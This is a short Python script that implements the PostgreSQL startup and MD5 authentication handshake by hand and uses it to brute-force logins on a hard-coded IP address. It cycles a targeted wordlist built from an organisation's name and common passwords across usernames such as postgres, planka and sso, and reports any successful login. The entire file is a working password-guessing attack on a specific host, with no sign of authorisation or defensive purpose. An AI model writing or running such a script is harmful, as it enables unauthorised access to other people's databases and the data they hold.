import socket, struct, hashlib, sys
HOST='139.59.244.26'; PORT=5432

def attempt(user, pw, db='postgres'):
    s=socket.socket(); s.settimeout(6)
    try:
        s.connect((HOST,PORT))
        params=b'user\x00'+user.encode()+b'\x00database\x00'+db.encode()+b'\x00client_encoding\x00UTF8\x00\x00'
        msg=struct.pack('!i',196608)+params
        s.sendall(struct.pack('!i',len(msg)+4)+msg)
        data=s.recv(1024)
        if not data: return 'no-response'
        if data[0:1]==b'E':
            t=data.decode('utf-8','ignore')
            return 'FAIL' if 'password authentication' in t else 'ERR '+t[:100]
        if data[0:1]==b'R':
            auth=struct.unpack('!i',data[5:9])[0]
            salt=data[9:13]
            p1=hashlib.md5(pw.encode()+user.encode()).hexdigest()
            p2='md5'+hashlib.md5(p1.encode()+salt).hexdigest()
            s.sendall(b'p'+struct.pack('!i',len(p2)+5)+p2.encode()+b'\x00')
            d2=s.recv(1024)
            if d2 and d2[0:1]==b'E': return 'FAIL'
            return 'SUCCESS '+repr(d2[:50])
        return 'OTHER '+repr(data[:50])
    except Exception as e:
        return 'ERR '+repr(e)
    finally:
        s.close()

pws=['kodegiri','Kodegiri','kodegiri123','Kodegiri123','Kodegiri123!','Kodegiri1234',
     'Kodegiri2026','Kodegiri2026!','Kodegiri@2026','kodegiri2026','Kodegiri!','kodegiri!',
     'kg2026','KG2026!','Planka2026!','planka2026','notsecretkey','P@ssw0rd123','admin123',
     'qwerty123','letmein','welcome1','Secret123','Password1!','Indonesia2026','kodegiri2025']
users=['postgres','planka','sso','kodegiri']
hit=False
for u in users:
    for p in pws:
        r=attempt(u,p)
        if r.startswith('SUCCESS'):
            print('*** HIT:',u,'/',p,'=>',r); hit=True; break
    if hit: break
print('done. hit=',hit)
